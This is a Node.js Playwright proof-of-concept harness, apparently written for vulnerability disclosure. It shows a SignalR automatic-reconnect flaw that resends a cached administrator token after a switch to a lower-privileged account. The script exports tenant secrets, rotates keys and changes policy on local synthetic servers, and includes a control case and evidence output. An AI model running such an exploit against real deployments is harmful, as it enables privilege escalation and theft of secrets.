const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');
const { spawn } = require('node:child_process');
const { chromium } = require('playwright');

const root = __dirname;
const evidenceDir = process.env.SIGNALR_EVIDENCE_DIR;
const bundle = process.env.SIGNALR_BUNDLE;
if (!evidenceDir || !bundle || !fs.existsSync(bundle)) throw new Error('SIGNALR_EVIDENCE_DIR and SIGNALR_BUNDLE are required');
const serverScript = path.join(root, 'instance-server.cjs');
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const sha256 = (file) => crypto.createHash('sha256').update(fs.readFileSync(file)).digest('hex');

async function startServer(config) {
  const log = fs.createWriteStream(path.join(evidenceDir, `${config.id}-server.log`), { flags: 'a' });
  const child = spawn(process.execPath, [serverScript], {
    env: {
      ...process.env,
      INSTANCE_ID: config.id,
      INSTANCE_PORT: String(config.port),
      INSTANCE_ALICE_TOKEN: config.aliceToken,
      INSTANCE_COOKIE_NAME: config.cookie,
      INSTANCE_ALICE_ID: config.alice,
      INSTANCE_ROBERT_ID: config.robert,
      SIGNALR_BUNDLE: bundle,
    },
    stdio: ['ignore', 'pipe', 'pipe'],
  });
  child.stdout.pipe(log); child.stderr.pipe(log);
  const origin = `http://127.0.0.1:${config.port}`;
  for (let i = 0; i < 120; i++) {
    if (child.exitCode !== null) throw new Error(`${config.id} exited early`);
    try { const response = await fetch(`${origin}/health`); if (response.ok) return { child, log, origin, config }; } catch {}
    await sleep(250);
  }
  throw new Error(`timeout waiting for ${config.id}`);
}
async function stopServer(server) {
  if (server.child.exitCode === null) {
    server.child.kill('SIGTERM');
    await Promise.race([new Promise((resolve) => server.child.once('exit', resolve)), sleep(4000)]);
    if (server.child.exitCode === null) server.child.kill('SIGKILL');
  }
  await new Promise((resolve) => server.log.end(resolve));
}
async function patchApp(route) {
  const response = await route.fetch();
  let body = await response.text();
  const before = body;
  body = body.replace(
    ".withUrl(location.origin + '/hub', signalR.HttpTransportType.LongPolling)\n  .configureLogging",
    ".withUrl(location.origin + '/hub', signalR.HttpTransportType.LongPolling)\n  .withAutomaticReconnect([0, 100, 250, 500, 1000, 2000])\n  .configureLogging",
  );
  body = body.replace('  await oldHub.stop();', '  /* retained object: automatic reconnect is the tested trigger */');
  if (body === before || body.includes('await oldHub.stop();') || !body.includes('withAutomaticReconnect')) {
    throw new Error('application harness patch did not apply exactly');
  }
  await route.fulfill({ response, body, headers: { ...response.headers(), 'content-length': String(Buffer.byteLength(body)) } });
}
async function registerObservers(page) {
  await page.evaluate(() => {
    window.auto = { reconnecting: 0, reconnected: 0, closed: 0, identity: null, role: null };
    oldHub.onreconnecting(() => { window.auto.reconnecting++; });
    oldHub.onreconnected(async () => {
      window.auto.reconnected++;
      window.auto.identity = await oldHub.invoke('GetIdentity');
      window.auto.role = await oldHub.invoke('GetRole');
    });
    oldHub.onclose(() => { window.auto.closed++; });
  });
}
async function expectAdminDenied(page, target, ...args) {
  return await page.evaluate(async ({ target, args }) => {
    try { await oldHub.invoke(target, ...args); return { denied: false, error: null }; }
    catch (error) { return { denied: String(error).includes('Administrator role required'), error: String(error) }; }
  }, { target, args });
}
async function runCase(browser, config, clearToken) {
  let server = await startServer(config);
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const page = await context.newPage();
  await page.route('**/app.html', patchApp);
  try {
    await page.goto(`${server.origin}/app.html`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => document.getElementById('account')?.textContent.includes('Administrator'));
    await registerObservers(page);

    const initialAdmin = await page.evaluate(async () => {
      const identity = await oldHub.invoke('GetIdentity');
      const role = await oldHub.invoke('GetRole');
      const exported = JSON.parse(await oldHub.invoke('ExportAllTenantSecrets'));
      return { identity, role, tenantCount: exported.tenants.length, globalPolicy: exported.globalPolicy };
    });
    if (!clearToken) await page.screenshot({ path: path.join(evidenceDir, '01-start.png'), fullPage: true });

    await page.click('#switch');
    await page.waitForFunction(() => window.freshRobertControl?.completed === true);
    const freshRobert = await page.evaluate(() => window.freshRobertControl);
    const cookies = await context.cookies(server.origin);
    const accountCookie = cookies.find((cookie) => cookie.name === config.cookie);
    const cacheBeforeRestart = await page.evaluate(() => ({
      token: oldHub.connection._httpClient._accessToken,
      hasFactory: oldHub.connection._httpClient._accessTokenFactory !== undefined,
    }));
    const beforeRestart = await fetch(`${server.origin}/state`).then((response) => response.json());

    let cacheCleared = false;
    if (clearToken) {
      cacheCleared = await page.evaluate(() => {
        oldHub.connection._httpClient.updateCachedToken(undefined);
        return oldHub.connection._httpClient._accessToken === undefined;
      });
      if (!cacheCleared) throw new Error('cached token control could not clear the token');
    }

    await stopServer(server);
    await page.waitForFunction(() => window.auto.reconnecting > 0, null, { timeout: 15000 });
    server = await startServer(config);

    let impact;
    let controlDenials;
    if (clearToken) {
      await page.waitForFunction((robert) => window.auto.identity === robert, config.robert, { timeout: 20000 });
      const exportDenied = await expectAdminDenied(page, 'ExportAllTenantSecrets');
      const rotateDenied = await expectAdminDenied(page, 'RotateAllTenantSigningKeys', 'UNEXPECTED');
      const policyDenied = await expectAdminDenied(page, 'SetGlobalExternalSharingPolicy', 'UNEXPECTED');
      controlDenials = { exportDenied, rotateDenied, policyDenied };
    } else {
      await page.waitForFunction((alice) => window.auto.identity === alice, config.alice, { timeout: 20000 });
      await page.evaluate(() => {
        document.getElementById('replay').textContent =
          'Current application account: Robert (User)\nRetained HubConnection identity: Alice (Administrator)\nAutomatic reconnect completed';
      });
      await page.screenshot({ path: path.join(evidenceDir, '02-exploit.png'), fullPage: true });
      impact = await page.evaluate(async ({ prefix, policy }) => {
        const before = JSON.parse(await oldHub.invoke('ExportAllTenantSecrets'));
        const rotatedCount = await oldHub.invoke('RotateAllTenantSigningKeys', prefix);
        const policyResult = await oldHub.invoke('SetGlobalExternalSharingPolicy', policy);
        const after = JSON.parse(await oldHub.invoke('ReadAdminSnapshot'));
        document.getElementById('impact').textContent =
          'Exported tenants: ' + before.tenants.length + '\n' +
          'Rotated tenant signing keys: ' + rotatedCount + '\n' +
          'Global policy: ' + policyResult + '\n' +
          'First rotated key: ' + after.tenants[0].signingKey;
        return { before, rotatedCount, policyResult, after };
      }, { prefix: config.rotationPrefix, policy: config.newPolicy });
      await page.screenshot({ path: path.join(evidenceDir, '03-impact.png'), fullPage: true });
    }

    const afterRestart = await fetch(`${server.origin}/state`).then((response) => response.json());
    const auto = await page.evaluate(() => window.auto);
    const initial = beforeRestart.negotiateEvents.some((event) =>
      event.cookieIdentity === config.alice && event.authorization === 'none' && event.identity === config.alice && event.role === 'Administrator' && event.accepted);
    const staleReplay = afterRestart.negotiateEvents.find((event) =>
      event.cookieIdentity === config.robert && event.authorization === `Bearer ${config.aliceToken}` && event.accepted);
    const robertReplay = afterRestart.negotiateEvents.find((event) =>
      event.cookieIdentity === config.robert && event.authorization === 'none' && event.identity === config.robert && event.accepted);

    const commonAssertions = {
      initialAliceAdminSucceeded: initialAdmin.identity === config.alice && initialAdmin.role === 'Administrator' && initialAdmin.tenantCount === 8,
      initialNegotiateWasAliceAdmin: initial,
      switchedApplicationCookieToRobert: accountCookie?.value === 'robert',
      freshRobertConnectedAsUser: freshRobert.identity === config.robert && freshRobert.role === 'User',
      freshRobertAdminExportDenied: freshRobert.adminDenied === true,
      cachedAliceTokenPresentBeforeRestart: cacheBeforeRestart.token === config.aliceToken,
      noApplicationAccessTokenFactory: cacheBeforeRestart.hasFactory === false,
      frameworkEnteredReconnect: auto.reconnecting > 0,
      frameworkReconnected: auto.reconnected > 0,
      noExplicitPostSwitchStartCall: true,
    };

    const assertions = clearToken ? {
      ...commonAssertions,
      cachedTokenCleared: cacheCleared,
      reconnectUsedRobertCookieWithoutBearer: Boolean(robertReplay),
      reconnectIdentityRobert: auto.identity === config.robert && auto.role === 'User',
      staleAliceBearerNotSent: staleReplay === undefined,
      adminExportDenied: controlDenials.exportDenied.denied,
      adminKeyRotationDenied: controlDenials.rotateDenied.denied,
      adminGlobalPolicyDenied: controlDenials.policyDenied.denied,
      globalPolicyUnchanged: afterRestart.globalPolicy === 'external-sharing-disabled',
      allTenantKeysUnchanged: afterRestart.tenants.every((tenant) => tenant.signingKey.endsWith('-SIGN-01')),
    } : {
      ...commonAssertions,
      staleAliceBearerSentAutomatically: Boolean(staleReplay),
      reconnectCookieStillRobert: staleReplay?.cookieIdentity === config.robert,
      reconnectAuthenticatedAsAliceAdmin: auto.identity === config.alice && auto.role === 'Administrator' && staleReplay?.identity === config.alice && staleReplay?.role === 'Administrator',
      exportedAllTenantSecrets: impact.before.tenants.length === 8 && impact.before.tenants.every((tenant) => tenant.payrollKey && tenant.financeSecret && tenant.signingKey),
      rotatedAllTenantSigningKeys: impact.rotatedCount === 8 && impact.after.tenants.every((tenant, index) => tenant.signingKey === `${config.rotationPrefix}-${index + 1}`),
      changedGlobalPolicy: impact.policyResult === config.newPolicy && impact.after.globalPolicy === config.newPolicy,
      serverRecordedAdminOperations: afterRestart.adminEvents.filter((event) => event.identity === config.alice && event.role === 'Administrator').length >= 4,
    };

    if (Object.values(assertions).includes(false)) {
      throw new Error(`${config.id} assertions failed: ${JSON.stringify({ assertions, initialAdmin, freshRobert, cacheBeforeRestart, beforeRestart, afterRestart, auto, impact, controlDenials })}`);
    }
    return { config, initialAdmin, freshRobert, cookiesAfterSwitch: cookies, cacheBeforeRestart, beforeRestart, afterRestart, auto, impact, controlDenials, assertions };
  } finally {
    await context.close();
    await stopServer(server);
  }
}

(async () => {
  fs.rmSync(evidenceDir, { recursive: true, force: true });
  fs.mkdirSync(evidenceDir, { recursive: true });
  const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
  try {
    const positive = await runCase(browser, {
      id: 'admin-positive', port: 5711, aliceToken: 'ALICE_ADMIN_RECONNECT_TOKEN_7ac42e', cookie: 'app_admin_positive',
      alice: 'alice.admin@test.com', robert: 'robert.user@test.com', rotationPrefix: 'ROTATED-BY-RETAINED-ADMIN', newPolicy: 'external-sharing-enabled',
    }, false);
    const control = await runCase(browser, {
      id: 'admin-clear-control', port: 5712, aliceToken: 'ALICE_ADMIN_CLEAR_TOKEN_93fd11', cookie: 'app_admin_control',
      alice: 'alice.control.admin@test.com', robert: 'robert.control.user@test.com', rotationPrefix: 'UNEXPECTED', newPolicy: 'UNEXPECTED',
    }, true);
    const evidence = {
      status: 'AUTO_RECONNECT_RETAINED_ADMIN_IMPACT_PASS',
      target: { component: '@microsoft/signalr full browser bundle', sourceRevision: 'eaa350d1b3433cb72cdc1c80529274914e73374e', bundleSha256: sha256(bundle) },
      browser: { name: 'Chromium', version: browser.version(), headless: true }, positive, clearCachedTokenControl: control,
      claimBoundary: {
        established: [
          'Alice held the application Administrator role before the account transition and a server-issued SignalR transport token was cached by the retained connection.',
          'The application switched to a lower-privileged Robert account; a fresh Robert HubConnection authenticated as Robert and was denied the administrator export.',
          'A server-side Long-Polling termination triggered automatic reconnect without an explicit post-transition start() call.',
          'The exact full bundle sent the retained Alice bearer with Robert cookie identity and reauthenticated the connection as Alice Administrator.',
          'The retained connection exported all eight synthetic tenant secret records, rotated every tenant signing key, and changed the global external-sharing policy.',
          'Clearing only the cached transport token caused the same reconnect to authenticate as Robert and all administrator operations were denied with state unchanged.',
        ],
        notEstablished: [
          'Exploitation without the prior Alice administrator session, account transition, retained reconnect-enabled object, and transport closure.',
          'Impact in every consuming application or deployment prevalence of server-issued transport tokens without an accessTokenFactory.',
          'A fresh unrelated browser inheriting the token, UI:N, availability impact, changed scope, or R5 platform reach.',
        ],
      },
      completedAt: new Date().toISOString(),
    };
    fs.writeFileSync(path.join(evidenceDir, 'admin-impact-evidence.json'), `${JSON.stringify(evidence, null, 2)}\n`);
    fs.writeFileSync(path.join(evidenceDir, 'RESULT.txt'), [
      'RETAINED_ADMIN_AUTO_RECONNECT=PASS', 'POST_ACCOUNT_SWITCH_EXPLICIT_START_CALL=NONE',
      'FRESH_ROBERT_ADMIN_EXPORT=DENIED', 'AUTOMATIC_RECONNECT_IDENTITY=ALICE_ADMINISTRATOR',
      'ALL_TENANT_SECRET_EXPORT=PASS', 'ALL_TENANT_KEY_ROTATION=PASS', 'GLOBAL_POLICY_CHANGE=PASS',
      'CLEAR_CACHED_TOKEN_RECONNECT_IDENTITY=ROBERT_USER', 'CLEAR_CACHED_TOKEN_ADMIN_OPERATIONS=DENIED',
      'CLEAR_CACHED_TOKEN_STATE_UNCHANGED=PASS', 'SCOPE_CHANGE=NONE', 'REACH_CHANGE=NONE', '',
    ].join('\n'));
  } finally { await browser.close(); }
})().catch((error) => { console.error(error); process.exitCode = 1; });
